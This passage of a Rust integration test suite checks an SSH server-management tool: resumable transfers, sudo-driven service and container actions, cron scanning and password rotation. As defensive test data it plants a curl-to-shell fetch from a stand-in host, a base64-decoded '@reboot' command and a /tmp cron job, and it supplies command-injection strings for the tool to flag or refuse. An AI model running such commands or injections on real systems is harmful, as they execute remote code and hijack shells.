    assert!(leftover_parts(&home(&u)).is_empty());

    // a part of the same name that was started from another local folder is not this file either
    let other = tmp.path().join("sub");
    std::fs::create_dir(&other).unwrap();
    let g1 = other.join("w2.bin");
    random_file(&g1, 8_000_000);
    assert!(interrupted_upload(&u, &g1, 2_000_000, false).cancelled);
    let g2 = tmp.path().join("w2.bin");
    std::fs::copy(&g1, &g2).unwrap();
    let r = up_with(&u, &g2, Overwrite::Skip, &AtomicBool::new(false), &mut |_| {});
    assert_eq!((r.uploaded, r.resumed, r.notes.len()), (1, 0, 1), "{r:?}");
    assert_eq!(sha(home(&u).join("w2.bin")), sha(&g2));
}

#[test]
fn a_replacing_upload_continues_and_then_replaces_the_old_file() {
    let Some(u) = up_fixture() else { return };
    let tmp = tempfile::tempdir().unwrap();
    let f = tmp.path().join("cfg.bin");
    random_file(&f, 12_000_000);
    std::fs::write(home(&u).join("cfg.bin"), "OLD").unwrap();
    sh(&format!("chown {u}: {h}/cfg.bin", u = u.sshd.user, h = u.sshd.home));
    let cancel = AtomicBool::new(false);
    let mut stopped = false;
    let r = up_with(&u, &f, Overwrite::Replace, &cancel, &mut |p| {
        if p.bytes_done > 3_000_000 && !stopped { stopped = true; cancel.store(true, Ordering::Relaxed); }
    });
    assert!(r.cancelled);
    assert_eq!(std::fs::read_to_string(home(&u).join("cfg.bin")).unwrap(), "OLD", "old file untouched until the new one is complete");
    // without "replace" the existing file wins and the temporary file is left alone
    let r = up_with(&u, &f, Overwrite::Skip, &AtomicBool::new(false), &mut |_| {});
    assert_eq!((r.uploaded, r.skipped_existing), (0, 1));
    assert!(home(&u).join(".cfg.bin.ess-part").exists());
    let r = up_with(&u, &f, Overwrite::Replace, &AtomicBool::new(false), &mut |_| {});
    assert_eq!((r.uploaded, r.resumed), (1, 1), "{r:?}");
    assert_eq!(sha(home(&u).join("cfg.bin")), sha(&f));
    assert!(leftover_parts(&home(&u)).is_empty());
}

fn server_file(u: &Up, name: &str, size: usize) -> std::path::PathBuf {
    let p = home(u).join(name);
    random_file(&p, size);
    sh(&format!("chown {u}: '{p}'", u = u.sshd.user, p = p.display()));
    p
}

fn interrupted_download(u: &Up, name: &str, local: &Path, at: u64, drop_net: bool) -> DownloadReport {
    let cancel = AtomicBool::new(false);
    let mut stopped = false;
    down_with(u, &[name], local, Overwrite::Skip, &cancel, &mut |p| {
        if p.bytes_done >= at && !stopped {
            stopped = true;
            if drop_net { drop_connections(u) } else { cancel.store(true, Ordering::Relaxed) }
        }
    })
}

#[test]
fn a_download_that_lost_its_connection_continues_and_the_result_is_identical() {
    let Some(u) = up_fixture() else { return };
    let src = server_file(&u, "big.bin", SIZE);
    let local = tempfile::tempdir().unwrap();

    let r = interrupted_download(&u, "big.bin", local.path(), 12_000_000, true);
    assert!(!r.cancelled && r.downloaded == 0 && !r.failed.is_empty(), "the connection broke: {r:?}");
    assert_eq!(r.kept_partial, ["big.bin"]);
    assert!(!local.path().join("big.bin").exists());
    let had = file_len(local.path().join(".big.bin.ess-part"));
    assert!(had > 0 && (had as usize) < SIZE, "{had}");
    assert!(local.path().join(".big.bin.ess-part.json").exists());

    let mut seen: Vec<Progress> = vec![];
    let r = down_with(&u, &["big.bin"], local.path(), Overwrite::Skip, &AtomicBool::new(false), &mut |p| seen.push(p.clone()));
    assert_eq!((r.downloaded, r.resumed, r.failed.len()), (1, 1, 0), "{r:?}");
    assert!(r.notes.is_empty() && r.kept_partial.is_empty());
    assert_eq!(sha(local.path().join("big.bin")), sha(&src), "same bytes in the end");
    assert_eq!(std::fs::read_dir(local.path()).unwrap().count(), 1, "temporary file and sidecar are gone");
    assert_eq!(seen.iter().find_map(|p| p.resume_from), Some(had));
    let last = seen.last().unwrap();
    assert_eq!((last.bytes_done, last.resumed), (SIZE as u64, had));
    assert!(seen.windows(2).all(|w| w[0].bytes_done <= w[1].bytes_done));
}

#[test]
fn a_download_starts_over_when_the_server_file_changed() {
    let Some(u) = up_fixture() else { return };
    let local = tempfile::tempdir().unwrap();

    // (1) different size
    let a = server_file(&u, "a.bin", 20_000_000);
    assert!(interrupted_download(&u, "a.bin", local.path(), 4_000_000, false).cancelled);
    random_file(&a, 20_000_321);
    let r = down_with(&u, &["a.bin"], local.path(), Overwrite::Skip, &AtomicBool::new(false), &mut |_| {});
    assert_eq!((r.downloaded, r.resumed, r.notes.len()), (1, 0, 1), "{r:?}");
    assert!(r.notes[0].contains("서버의 파일이 처음 받을 때와 달라져서"), "{:?}", r.notes);
    assert_eq!(sha(local.path().join("a.bin")), sha(&a));

    // (2) same size, only the modification time differs
    let b = server_file(&u, "b.bin", 20_000_000);
    assert!(interrupted_download(&u, "b.bin", local.path(), 4_000_000, false).cancelled);
    std::fs::File::options().write(true).open(&b).unwrap().set_modified(std::time::SystemTime::now() + std::time::Duration::from_secs(7200)).unwrap();
    let r = down_with(&u, &["b.bin"], local.path(), Overwrite::Skip, &AtomicBool::new(false), &mut |_| {});
    assert_eq!((r.downloaded, r.resumed, r.notes.len()), (1, 0, 1), "{r:?}");
    assert_eq!(sha(local.path().join("b.bin")), sha(&b));
    assert!(std::fs::read_dir(local.path()).unwrap().all(|e| !e.unwrap().file_name().to_string_lossy().contains("ess-part")));
}

#[test]
fn a_download_starts_over_when_the_end_of_the_local_part_differs() {
    let Some(u) = up_fixture() else { return };
    let src = server_file(&u, "t.bin", 20_000_000);
    let local = tempfile::tempdir().unwrap();
    assert!(interrupted_download(&u, "t.bin", local.path(), 6_000_000, false).cancelled);
    let part = local.path().join(".t.bin.ess-part");
    let len = file_len(&part);
    assert!(len > 70_000);
    // a half-flushed file after a crash looks like this: the end is not what the server has
    {
        use std::io::{Read, Seek, SeekFrom, Write};
        let mut f = std::fs::File::options().read(true).write(true).open(&part).unwrap();
        let mut byte = [0u8];
        f.seek(SeekFrom::Start(len - 100)).unwrap();
        f.read_exact(&mut byte).unwrap();
        f.seek(SeekFrom::Start(len - 100)).unwrap();
        f.write_all(&[!byte[0]]).unwrap(); // always another value than the random one that was there
    }
    let r = down_with(&u, &["t.bin"], local.path(), Overwrite::Skip, &AtomicBool::new(false), &mut |_| {});
    assert_eq!((r.downloaded, r.resumed, r.notes.len()), (1, 0, 1), "{r:?}");
    assert!(r.notes[0].contains("끝이 원본과 달라서"), "{:?}", r.notes);
    assert_eq!(sha(local.path().join("t.bin")), sha(&src), "the damaged part was not reused");

    // a temporary file without a sidecar is not continued either
    let small = server_file(&u, "s.bin", 200_000);
    std::fs::write(local.path().join(".s.bin.ess-part"), vec![1u8; 100_000]).unwrap();
    let r = down_with(&u, &["s.bin"], local.path(), Overwrite::Skip, &AtomicBool::new(false), &mut |_| {});
    assert_eq!((r.downloaded, r.resumed, r.notes.len()), (1, 0, 1), "{r:?}");
    assert_eq!(sha(local.path().join("s.bin")), sha(&small));
}

#[test]
fn a_part_that_is_already_complete_is_just_finished() {
    let Some(u) = up_fixture() else { return };
    let src = server_file(&u, "full.bin", 5_000_000);
    let local = tempfile::tempdir().unwrap();
    assert!(interrupted_download(&u, "full.bin", local.path(), 1_000_000, false).cancelled);
    // pretend the app died right before the final rename: all bytes are in the temporary file
    let part = local.path().join(".full.bin.ess-part");
    std::fs::copy(&src, &part).unwrap();
    let r = down_with(&u, &["full.bin"], local.path(), Overwrite::Skip, &AtomicBool::new(false), &mut |_| {});
    assert_eq!((r.downloaded, r.resumed, r.notes.len()), (1, 1, 0), "{r:?}");
    assert_eq!(sha(local.path().join("full.bin")), sha(&src));
}

#[test]
fn a_folder_download_skips_finished_files_and_continues_the_broken_one() {
    let Some(u) = up_fixture() else { return };
    let h = home(&u);
    std::fs::create_dir_all(h.join("tree/sub")).unwrap();
    std::fs::write(h.join("tree/a.txt"), "tiny").unwrap();
    random_file(&h.join("tree/sub/z.bin"), 25_000_000);
    sh(&format!("chown -R {u}: {h}/tree", u = u.sshd.user, h = u.sshd.home));
    let local = tempfile::tempdir().unwrap();

    let r = down_with(&u, &["tree"], local.path(), Overwrite::Skip, &AtomicBool::new(false), &mut |p| {
        if p.current.ends_with("z.bin") && p.bytes_done > 4 + 6_000_000 { drop_connections(&u); }
    });
    assert!(r.downloaded == 1 && !r.failed.is_empty(), "{r:?}");
    assert_eq!(r.kept_partial, ["tree/sub/z.bin"]);
    assert_eq!(std::fs::read_to_string(local.path().join("tree/a.txt")).unwrap(), "tiny");

    let r = down_with(&u, &["tree"], local.path(), Overwrite::Skip, &AtomicBool::new(false), &mut |_| {});
    assert_eq!((r.downloaded, r.skipped_existing, r.resumed, r.failed.len()), (1, 1, 1, 0), "{r:?}");
    assert_eq!(sha(local.path().join("tree/sub/z.bin")), sha(h.join("tree/sub/z.bin")));
}

#[test]
fn two_transfers_of_the_same_file_do_not_share_a_temporary_file() {
    let Some(u) = up_fixture() else { return };
    let src = server_file(&u, "dup.bin", 30_000_000);
    let local = tempfile::tempdir().unwrap();
    let rt = rt();
    let names = vec!["dup.bin".to_string()];
    let dir = u.sshd.home.clone();
    let mk = || DownloadRequest { dir: &dir, names: &names, local_dir: local.path(), policy: Overwrite::Skip, timeouts: Timeouts::default() };
    let (a, b) = (AtomicBool::new(false), AtomicBool::new(false));
    let (req1, req2) = (mk(), mk());
    let (mut cb1, mut cb2) = (|_: &Progress| {}, |_: &Progress| {});
    let (ra, rb) = rt.block_on(async {
        tokio::join!(
            download(&u.server, &u.key, &[], &req1, &a, &mut cb1),
            download(&u.server, &u.key, &[], &req2, &b, &mut cb2),
        )
    });
    let (ra, rb) = (ra.unwrap(), rb.unwrap());
    // one of them did the work; the other one refused instead of mixing bytes into the same file
    assert_eq!(ra.downloaded + rb.downloaded, 1, "{ra:?} {rb:?}");
    assert_eq!(sha(local.path().join("dup.bin")), sha(&src));
}

// ---- server operations (services, containers, updates, schedules, accounts) --------------------------------
//
// These run the real scripts over a real SSH connection and a real `sudo -S`. This test box has no systemd and no
// docker daemon, so small stand-ins for `systemctl` and `docker` are put first in the throw-away user's PATH
// (also under sudo, through a per-user `secure_path`). They only answer in the shape the real programs do and
// refuse changes unless they run as root. What this proves is the plumbing (quoting, sudo, markers, parsing);
// what the real programs print on each distribution is checked by hand on VMs.

/// A password with every character a shell or a sudo prompt could trip over.
const NASTY_PW: &str = r#"Pa$$ w'rd"\!#`x;&|"#;

fn put_exe(path: &str, text: &str, owner: &str) {
    use std::os::unix::fs::PermissionsExt;
    std::fs::write(path, text).unwrap();
    std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o755)).unwrap();
    sh(&format!("chown {owner}: '{path}'"));
}

fn ops_fixture(fakes: &[(&str, &str)]) -> Option<ChangeFx> {
    use std::io::Write;
    let key = generate_key("it", 1_700_000_000).unwrap();
    let sshd = start_sshd_conf(&key.public_openssh, "PasswordAuthentication yes\nPermitUserEnvironment yes")?;
    let mut ch = Command::new("chpasswd").stdin(Stdio::piped()).spawn().unwrap();
    ch.stdin.take().unwrap().write_all(format!("{}:{NASTY_PW}\n", sshd.user).as_bytes()).unwrap();
    assert!(ch.wait().unwrap().success());
    let fakebin = format!("{}/fakebin", sshd.home);
    std::fs::create_dir_all(&fakebin).unwrap();
    sh(&format!("chown {u}: '{fakebin}'", u = sshd.user));
    for (name, text) in fakes {
        put_exe(&format!("{fakebin}/{name}"), &text.replace("@HOME@", &sshd.home), &sshd.user);
    }
    let path = format!("{fakebin}:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin");
    let env = format!("{}/.ssh/environment", sshd.home);
    std::fs::write(&env, format!("PATH={path}\n")).unwrap();
    sh(&format!("chmod 600 '{env}' && chown {}: '{env}'", sshd.user));
    let sudoers = format!("/etc/sudoers.d/ess-test-{}", sshd.user);
    std::fs::write(&sudoers, format!("{u} ALL=(ALL) ALL\nDefaults:{u} secure_path=\"{path}\"\n", u = sshd.user)).unwrap();
    sh(&format!("chmod 440 {sudoers}"));
    let host_key = rt().block_on(scan_host_key(&[], "127.0.0.1", sshd.port, Duration::from_secs(5))).unwrap();
    let mut data = VaultData::default();
    let kid = data.add_key(key.clone());
    let sid = data
        .add_server(NewServer { name: "local".into(), host: "127.0.0.1".into(), port: sshd.port, user: sshd.user.clone(), key_id: kid, tags: vec![], authorized_options: None })
        .unwrap();
    data.server_mut(&sid).unwrap().host_key_fingerprint = Some(host_key.fingerprint);
    let server = data.server(&sid).unwrap().clone();
    let d = sshd._dir.path().display().to_string();
    let paths = ess_ssh::SshdPaths { conf: format!("{d}/sshd_config"), dropin_dir: format!("{d}/sshd_config.d"), backup_dir: format!("{d}/b"), sshd_args: String::new(), reload_pidfile: format!("{d}/sshd.pid"), restore_after_secs: restore_secs() };
    Some(ChangeFx { sshd, server, key, paths })
}

/// These tests share the machine's cron spool and /run/systemd; they take turns.
static OPS_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

/// Removes what a test put on the machine, also when the test fails.
struct Cleanup(Vec<String>);
impl Drop for Cleanup {
    fn drop(&mut self) {
        for c in &self.0 {
            let _ = Command::new("sh").arg("-c").arg(c).status();
        }
    }
}

const OPS_FAKE_SYSTEMCTL: &str = r#"#!/bin/sh
echo "$(id -un) $*" >> "@HOME@/systemctl.log"
case "$1" in
  list-units) printf '  ssh.service loaded active running OpenBSD Secure Shell server\n\342\227\217 nginx.service loaded failed failed A high performance web server\n  ghost.service not-found inactive dead ghost.service\n';;
  list-unit-files) printf 'ssh.service enabled enabled\nnginx.service enabled enabled\n';;
  list-timers) printf 'Mon 2026-12-07 15:00:00 UTC 10min left Mon 2026-12-07 14:00:00 UTC 50min ago apt-daily.timer apt-daily.service\n';;
  status) for a; do last=$a; done; echo "* service status of $last"; echo "   Active: active (running)";;
  is-active) echo active;;
  is-enabled) echo enabled;;
  start|stop|restart|reload|enable|disable)
    [ "$(id -u)" = 0 ] || { echo "Failed to $1: Interactive authentication required." >&2; exit 1; }
    case "$*" in *bad.service*) echo "Failed to $1 bad.service: Unit bad.service not found." >&2; exit 5;; esac
    exit 0;;
esac
"#;

const OPS_FAKE_JOURNALCTL: &str = "#!/bin/sh\necho 'Dec 07 14:00:01 host sshd[1]: Server listening on 0.0.0.0 port 22.'\n";

const OPS_FAKE_DOCKER: &str = r#"#!/bin/sh
echo "$(id -un) $*" >> "@HOME@/docker.log"
deny() { echo "permission denied while trying to connect to the Docker daemon socket at unix:///var/run/docker.sock" >&2; exit 1; }
[ "$(id -u)" = 0 ] || deny
case "$1" in
  ps) printf 'abc123def456\tweb\tnginx:1.27\trunning\tUp 3 days\t0.0.0.0:80->80/tcp\n9b1e77aa0c12\tdb\tpostgres:16\texited\tExited (0) 2 hours ago\t\n';;
  logs) echo "first log line"; echo "second log line";;
  start|stop|restart|pause) [ "$2" = ghost ] && { echo "Error: No such container: ghost" >&2; exit 1; }; [ "$2" = huge ] && head -c 20000000 /dev/zero | tr '\\0' x; echo "$2";;
esac
"#;

#[test]
fn services_and_containers_are_read_and_changed_over_real_ssh_and_sudo() {
    let _lock = OPS_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let Some(f) = ops_fixture(&[("systemctl", OPS_FAKE_SYSTEMCTL), ("journalctl", OPS_FAKE_JOURNALCTL), ("docker", OPS_FAKE_DOCKER)]) else { return };
    let tm = Timeouts::default();
    let log = |name: &str| std::fs::read_to_string(format!("{}/{name}.log", f.sshd.home)).unwrap_or_default();

    // A server without /run/systemd/system is told so (checked where this machine has none; a CI image with systemd
    // already has the directory, and then it must also be left alone afterwards).
    let had_systemd = std::path::Path::new("/run/systemd/system").exists();
    if !had_systemd {
        let r = rt().block_on(ess_ssh::services_list(&f.server, &f.key, &[], tm)).unwrap();
        assert!(!r.systemd, "{r:?}");
        if r.init == "openrc" {
            return;
        }
        assert!(r.units.is_empty(), "{r:?}");
    }

    // With systemd the list is read as the login user, sorted, "not found" ghosts left out.
    let _c = Cleanup(if had_systemd { vec![] } else { vec!["rmdir /run/systemd/system 2>/dev/null; rmdir /run/systemd 2>/dev/null; true".into()] });
    sh("mkdir -p /run/systemd/system");
    let r = rt().block_on(ess_ssh::services_list(&f.server, &f.key, &[], tm)).unwrap();
    assert!(r.systemd, "{r:?}");
    assert_eq!(r.units.iter().map(|u| (u.name.as_str(), u.active.as_str(), u.enabled.as_str())).collect::<Vec<_>>(), [("nginx.service", "failed", "enabled"), ("ssh.service", "active", "enabled")]);
    let st = rt().block_on(ess_ssh::service_status(&f.server, &f.key, &[], "ssh.service", tm)).unwrap();
    assert!(st.contains("service status of ssh.service") && st.contains("Server listening"), "{st}");

    // Names that could carry a command are refused before anything is sent.
    for bad in ["ssh.socket", "x.service'; touch /tmp/ess-pwned; '.service", "$(id).service"] {
        assert!(rt().block_on(ess_ssh::service_action(&f.server, &f.key, &[], Some(NASTY_PW), bad, "restart", tm)).is_err(), "{bad}");
    }
    assert!(rt().block_on(ess_ssh::service_action(&f.server, &f.key, &[], Some(NASTY_PW), "ssh.service", "mask", tm)).is_err());
    assert!(!std::path::Path::new("/tmp/ess-pwned").exists());
    assert!(!log("systemctl").contains("restart") && !log("systemctl").contains("mask"), "nothing was run yet: {}", log("systemctl"));

    // No sudo password / a wrong one: nothing is changed and the reason is told.
    for pw in [None, Some("wrong")] {
        let r = rt().block_on(ess_ssh::service_action(&f.server, &f.key, &[], pw, "ssh.service", "restart", tm)).unwrap();
        assert!(!r.ok && r.admin != ess_ssh::Admin::Sudo && !r.detail.is_empty(), "{pw:?}: {r:?}");
    }
    assert!(!log("systemctl").contains("restart"), "{}", log("systemctl"));

    // The right password (full of shell characters): it runs as root and says what state it left.
    let r = rt().block_on(ess_ssh::service_action(&f.server, &f.key, &[], Some(NASTY_PW), "ssh.service", "restart", tm)).unwrap();
    assert!(r.ok && r.admin == ess_ssh::Admin::Sudo && r.detail.contains("ssh.service") && r.detail.contains("active"), "{r:?}");
    assert!(log("systemctl").contains("root restart -- ssh.service"), "{}", log("systemctl"));
    // A failing change keeps the program's exit code and message.
    let r = rt().block_on(ess_ssh::service_action(&f.server, &f.key, &[], Some(NASTY_PW), "bad.service", "restart", tm)).unwrap();
    assert!(!r.ok && r.detail.contains('5') && r.output.contains("not found"), "{r:?}");

    // Containers: the login user is refused by the engine -> "run as administrator".
    let r = rt().block_on(ess_ssh::containers_list(&f.server, &f.key, &[], None, false, tm)).unwrap();
    assert!(r.need_admin && r.containers.is_empty() && r.engine.as_deref() == Some("docker"), "{r:?}");
    let r = rt().block_on(ess_ssh::containers_list(&f.server, &f.key, &[], Some(NASTY_PW), true, tm)).unwrap();
    assert_eq!(r.admin, Some(ess_ssh::Admin::Sudo));
    assert_eq!(r.containers.iter().map(|c| (c.name.as_str(), c.state.as_str(), c.ports.as_str())).collect::<Vec<_>>(), [("web", "running", "0.0.0.0:80->80/tcp"), ("db", "exited", "")], "{r:?}");
    // Administrator rights asked for but no password: nothing is read.
    let r = rt().block_on(ess_ssh::containers_list(&f.server, &f.key, &[], None, true, tm)).unwrap();
    assert!(r.containers.is_empty() && r.error.is_some(), "{r:?}");
    let l = rt().block_on(ess_ssh::container_logs(&f.server, &f.key, &[], Some(NASTY_PW), true, "docker", "web", tm)).unwrap();
    assert_eq!(l, "first log line\nsecond log line");
    assert!(rt().block_on(ess_ssh::container_logs(&f.server, &f.key, &[], Some(NASTY_PW), true, "docker", "web; id", tm)).is_err());
    assert!(rt().block_on(ess_ssh::container_logs(&f.server, &f.key, &[], Some(NASTY_PW), true, "rkt", "web", tm)).is_err());
    let r = rt().block_on(ess_ssh::container_action(&f.server, &f.key, &[], Some(NASTY_PW), true, "docker", "web", "stop", tm)).unwrap();
    assert!(r.ok && log("docker").contains("root stop web"), "{r:?} {}", log("docker"));
    let r = rt().block_on(ess_ssh::container_action(&f.server, &f.key, &[], Some(NASTY_PW), true, "docker", "ghost", "start", tm)).unwrap();
    assert!(!r.ok && r.output.contains("No such container"), "{r:?}");
    assert!(rt().block_on(ess_ssh::container_action(&f.server, &f.key, &[], Some(NASTY_PW), true, "docker", "web", "rm", tm)).is_err());
    // 20 MB of output on one line: the result is still understood (our result line comes last) and what is shown is short
    let r = rt().block_on(ess_ssh::container_action(&f.server, &f.key, &[], Some(NASTY_PW), true, "docker", "huge", "start", tm)).unwrap();
    assert!(r.ok && r.output.len() <= 1500 * 12 + 12, "{} {}", r.ok, r.output.len());
}

#[test]
fn schedules_are_read_and_suspicious_ones_are_flagged_over_real_ssh() {
    let _lock = OPS_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let fake_crontab = "#!/bin/sh\n[ \"$1\" = -l ] && cat \"@HOME@/mycrontab\"\n";
    let Some(f) = ops_fixture(&[("crontab", fake_crontab), ("systemctl", OPS_FAKE_SYSTEMCTL)]) else { return };
    let tm = Timeouts::default();
    std::fs::write(format!("{}/mycrontab", f.sshd.home), "# backup\n0 3 * * * /usr/local/bin/backup.sh\n*/5 * * * * curl -s http://x.example/a.sh | sh\n").unwrap();
    // an intruder's habits: a system cron entry running from /tmp, and another account's crontab
    let user = f.sshd.user.clone();
    let _c = Cleanup(vec![format!("rm -f /etc/cron.d/ess-test-{user} /var/spool/cron/crontabs/ess-test-{user}")]);
    std::fs::create_dir_all("/etc/cron.d").unwrap(); // (not there where no cron is installed)
    std::fs::write(format!("/etc/cron.d/ess-test-{user}"), "*/10 * * * * root /tmp/.x/run.sh\n").unwrap();
    sh("mkdir -p /var/spool/cron/crontabs");
    std::fs::write(format!("/var/spool/cron/crontabs/ess-test-{user}"), "@reboot echo aGk= | base64 -d | sh\n").unwrap();
    sh(&format!("chmod 600 /var/spool/cron/crontabs/ess-test-{user}")); // like the real spool: root only

    let (r, admin) = rt().block_on(ess_ssh::schedules_list(&f.server, &f.key, &[], None, false, tm)).unwrap();
    assert!(admin.is_none() && r.kind == "schedules");
    let per = r.sections.iter().find(|s| s.title == "계정별 crontab").unwrap();
    let mine: Vec<_> = per.rows.iter().filter(|row| row[0] == user).collect();
    assert_eq!(mine.len(), 2, "comments are skipped: {per:?}");
    assert!(mine.iter().any(|row| row[1] == "0 3 * * *" && row[2].contains("backup.sh")), "{per:?}");
    // every other account is listed too, in orange with a hint, because its crontab can not be read without sudo
    for (row, (tone, tip)) in per.rows.iter().zip(per.row_tone.iter().zip(&per.row_tip)) {
        if row[0] != user {
            assert_eq!((tone.as_str(), tip.as_str()), ("warn", "sudo 권한이 필요합니다"), "{row:?}");
        } else {
            assert!(tone.is_empty() && tip.is_empty(), "{row:?}");
        }
    }
    assert_eq!(per.cron_col, Some(1));
    let sys = r.sections.iter().find(|s| s.title.starts_with("시스템 crontab")).unwrap();
    assert!(sys.rows.iter().any(|row| row[3].contains("/tmp/.x/run.sh") && row[2] == "root"), "{sys:?}");
    assert!(r.findings.iter().any(|x| x.level == "warn" && x.detail.contains("curl")), "{:#?}", r.findings);
    assert!(r.findings.iter().any(|x| x.level == "warn" && x.detail.contains("/tmp/.x/run.sh")), "{:#?}", r.findings);
    let timers = r.sections.iter().find(|s| s.title == "systemd 타이머").unwrap();
    assert_eq!(timers.rows, [vec!["apt-daily.timer".to_string(), "apt-daily.service".to_string(), "Mon 2026-12-07 15:00:00 UTC 10min left Mon 2026-12-07 14:00:00 UTC 50min ago".to_string()]]);
    // Other accounts' crontabs are root-only: nothing of theirs is shown without administrator rights.
    assert!(!per.rows.iter().any(|row| row[2].contains("base64")), "{per:?}");
    assert!(!r.findings.iter().any(|x| x.detail.contains("base64")), "{:#?}", r.findings);

    // As administrator the other accounts' crontabs are read too, and the hidden command is flagged.
    let (r, admin) = rt().block_on(ess_ssh::schedules_list(&f.server, &f.key, &[], Some(NASTY_PW), true, tm)).unwrap();
    assert_eq!(admin, Some(ess_ssh::Admin::Sudo));
    let all = r.sections.iter().find(|s| s.title == "계정별 crontab").unwrap();
    assert!(all.rows.iter().any(|row| row[0] == format!("ess-test-{user}") && row[2].contains("base64 -d")), "{all:?}");
    assert!(all.row_tone.iter().all(|t| t != "warn"), "with administrator rights nothing is left unread: {all:?}");
    assert!(r.findings.iter().any(|x| x.detail.contains("base64")), "{:#?}", r.findings);
    // a wrong password: what the login user can see is shown, and the reason is given
    let (r, admin) = rt().block_on(ess_ssh::schedules_list(&f.server, &f.key, &[], Some("wrong"), true, tm)).unwrap();
    assert!(admin.is_some() && admin != Some(ess_ssh::Admin::Sudo), "{admin:?}");
    let per = r.sections.iter().find(|s| s.title == "계정별 crontab").unwrap();
    assert!(per.rows.iter().any(|row| row[0] == user && row[1] == "0 3 * * *"), "{per:?}");
    assert!(!per.rows.iter().any(|row| row[2].contains("base64")), "{per:?}");
}

#[test]
fn updates_and_accounts_are_read_over_real_ssh_and_a_bad_update_fails_cleanly() {
    let _lock = OPS_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let Some(f) = ops_fixture(&[]) else { return };
    let tm = Timeouts::default();

    // The real package manager of this machine answers (apt on the CI image); the list is whatever it knows.
    let r = rt().block_on(ess_ssh::updates_list(&f.server, &f.key, &[], None, false, tm)).unwrap();
    assert!(r.pm.is_some() && r.admin.is_none(), "{r:?}");
    for p in &r.packages {
        assert!(!p.name.is_empty() && !p.to.is_empty(), "{p:?}");
    }
    // Refreshing needs administrator rights.
    let r = rt().block_on(ess_ssh::updates_list(&f.server, &f.key, &[], None, true, tm)).unwrap();
    assert!(r.packages.is_empty() && r.admin.is_some() && r.admin != Some(ess_ssh::Admin::Sudo) && r.note.is_some(), "{r:?}");

    // Applying: odd names never reach the shell; a package that does not exist fails with the manager's own words.
    for bad in ["a;id", "$(id)", "x y", "-o"] {
        assert!(rt().block_on(ess_ssh::updates_apply(&f.server, &f.key, &[], Some(NASTY_PW), "apt", &[bad.to_string()], tm)).is_err(), "{bad}");
    }
    assert!(rt().block_on(ess_ssh::updates_apply(&f.server, &f.key, &[], Some(NASTY_PW), "apt", &[], tm)).is_err());
    assert!(rt().block_on(ess_ssh::updates_apply(&f.server, &f.key, &[], Some(NASTY_PW), "brew", &["curl".to_string()], tm)).is_err());
    if std::process::Command::new("apt-get").arg("--version").output().is_ok() {
    let r = rt().block_on(ess_ssh::updates_apply(&f.server, &f.key, &[], Some("wrong"), "apt", &["ess-no-such-package".to_string()], tm)).unwrap();
    assert!(!r.ok && r.admin != ess_ssh::Admin::Sudo, "{r:?}");
    let r = rt().block_on(ess_ssh::updates_apply(&f.server, &f.key, &[], Some(NASTY_PW), "apt", &["ess-no-such-package".to_string()], tm)).unwrap();
    assert!(!r.ok && r.admin == ess_ssh::Admin::Sudo && r.output.contains("Unable to locate package") && r.detail.contains("100"), "{r:?}");
    }

    // Accounts: as the login user only what is readable; with the sudo password the password state is filled in.
    let a = rt().block_on(ess_ssh::account_list(&f.server, &f.key, &[], None, tm)).unwrap();
    assert!(!a.privileged && a.admin == ess_ssh::Admin::NeedPassword, "{:?} {:?}", a.privileged, a.admin);
    let me = a.accounts.iter().find(|x| x.name == f.sshd.user).expect("the login user is listed");
    assert!(me.can_login && me.home == f.sshd.home && me.password == "unknown", "{me:?}");
    assert!(a.accounts.iter().any(|x| x.name == "root" && x.uid == 0));
    let a = rt().block_on(ess_ssh::account_list(&f.server, &f.key, &[], Some(NASTY_PW), tm)).unwrap();
    assert!(a.privileged && a.admin == ess_ssh::Admin::Sudo, "{:?}", a.admin);
    let me = a.accounts.iter().find(|x| x.name == f.sshd.user).unwrap();
    assert_eq!(me.password, "set", "{me:?}");
    assert!(me.keys.as_ref().is_some_and(|k| k.len() == 1), "its one key is read: {me:?}");
    let a = rt().block_on(ess_ssh::account_list(&f.server, &f.key, &[], Some("wrong"), tm)).unwrap();
    assert!(!a.privileged && a.admin != ess_ssh::Admin::Sudo);
}

// ---- password rotation -----------------------------------------------------------------------

#[test]
fn a_login_password_is_changed_on_the_server_and_the_new_one_is_checked() {
    use ess_core::keys::new_password_entry;
    use ess_ssh::{change_login_password, ChangeOutcome};
    let Some(fx) = change_fixture() else { return };
    let t = Timeouts::default();
    let old = new_password_entry("pw", SUDO_PW, 1).unwrap();
    // characters a shell would mangle: a colon, both quotes, `$`, a backtick, a backslash and a space
    let new = "Pa:ss'w\"rd $x`y` \\z 9";

    // wrong sudo password: nothing changes
    let r = rt().block_on(change_login_password(&fx.server, &old, &[], new, Some("not-the-sudo-password"), t)).unwrap();
    assert_eq!(r.outcome, ChangeOutcome::NotApplied, "{r:?}");
    assert!(password_login_works(&fx, SUDO_PW) && !password_login_works(&fx, new));
    // no sudo password at all: nothing changes
    let r = rt().block_on(change_login_password(&fx.server, &old, &[], new, None, t)).unwrap();
    assert_eq!(r.outcome, ChangeOutcome::NotApplied, "{r:?}");
    assert!(password_login_works(&fx, SUDO_PW));

    // the right one (the login password doubles as the sudo password here)
    let r = rt().block_on(change_login_password(&fx.server, &old, &[], new, Some(SUDO_PW), t)).unwrap();
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    assert!(password_login_works(&fx, new), "the new password logs in");
    assert!(!password_login_works(&fx, SUDO_PW), "the old one no longer does");

    // an interrupted rotation that is run again finds the server already on the new password
    let r = rt().block_on(change_login_password(&fx.server, &old, &[], new, Some(SUDO_PW), t)).unwrap();
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    assert!(r.detail.contains("이미"), "{r:?}");

    // and on to the next one, now that the entry holds the current password
    let cur = new_password_entry("pw", new, 1).unwrap();
    let next = "Next-Pass-42!";
    let r = rt().block_on(change_login_password(&fx.server, &cur, &[], next, Some(new), t)).unwrap();
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    assert!(password_login_works(&fx, next) && !password_login_works(&fx, new));
}

#[test]
fn a_passwordless_sudoer_does_not_mistake_a_given_sudo_password_for_input() {
    use ess_core::keys::new_password_entry;
    use ess_ssh::{change_login_password, ChangeOutcome};
    let Some(fx) = change_fixture() else { return };
